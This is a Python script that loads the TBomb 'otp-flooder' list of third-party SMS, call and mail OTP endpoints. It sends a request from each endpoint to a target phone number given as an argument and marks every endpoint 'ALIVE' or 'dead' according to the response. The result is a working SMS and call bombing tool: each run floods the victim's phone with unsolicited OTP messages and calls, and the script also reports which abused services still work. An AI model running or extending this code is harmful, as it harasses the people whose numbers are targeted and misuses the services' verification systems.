#!/usr/bin/env python3
"""Live-probe every TBomb apidata.json entry against a real phone number.

Replicates APIProvider.request(): substitute {target}/{cc}, send via
requests, success = identifier substring present in response text.

Usage: python3 scripts/tbomb_probe.py <target> [cc]
Writes /tmp/tbomb_probe.json and prints a classification table.
"""
import json
import sys
import time
import urllib.parse

import requests

TARGET = sys.argv[1] if len(sys.argv) > 1 else "15551234567"
CC = sys.argv[2] if len(sys.argv) > 2 else "1"
UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")

DATA = json.load(open("/tmp/otp-flooder/TBomb/apidata.json"))
TIMEOUT = 15

results = []


def sub(s):
    if isinstance(s, str):
        return s.replace("{target}", TARGET).replace("{cc}", CC)
    if isinstance(s, dict):
        return {k: sub(v) for k, v in s.items()}
    if isinstance(s, list):
        return [sub(v) for v in s]
    return s


def probe(entry, mode):
    name = entry.get("name", "?")
    cfg = sub(entry)
    identifier = str(cfg.pop("identifier", "")).lower()
    cfg.pop("cc_target", None)
    cfg.pop("name", None)
    cfg["timeout"] = TIMEOUT
    headers = dict(cfg.pop("headers", {}) or {})
    headers.setdefault("User-Agent", UA)
    if "data" in cfg and isinstance(cfg["data"], dict):
        ctype = headers.get("Content-Type", "")
        if "urlencoded" in ctype:
            cfg["data"] = urllib.parse.urlencode(cfg["data"])
    cookies = cfg.pop("cookies", None)
    try:
        r = requests.request(**cfg, headers=headers, cookies=cookies)
        text = r.text
        ok = (identifier in text.lower()) if identifier else (r.status_code == 200)
        snippet = " ".join(text.split())[:90]
        return (mode, name, r.status_code, ok, snippet)
    except Exception as e:
        return (mode, name, "ERR", False, repr(e)[:90])


for mode in ("sms", "call", "mail"):
    groups = DATA.get(mode, {})
    for cc, entries in groups.items():
        for e in entries:
            results.append(probe(e, f"{mode}/{cc}"))
            time.sleep(0.3)

alive = [r for r in results if r[3]]
dead = [r for r in results if not r[3]]
for mode, name, code, ok, snippet in results:
    flag = "ALIVE" if ok else "dead "
    print(f"{flag} {mode:10s} {name:16s} {code}  {snippet}")

print(f"\n{len(alive)} alive / {len(dead)} dead / {len(results)} total")
json.dump([{"mode": m, "name": n, "code": c, "ok": ok, "snippet": s}
           for m, n, c, ok, s in results],
          open("/tmp/tbomb_probe.json", "w"), indent=1)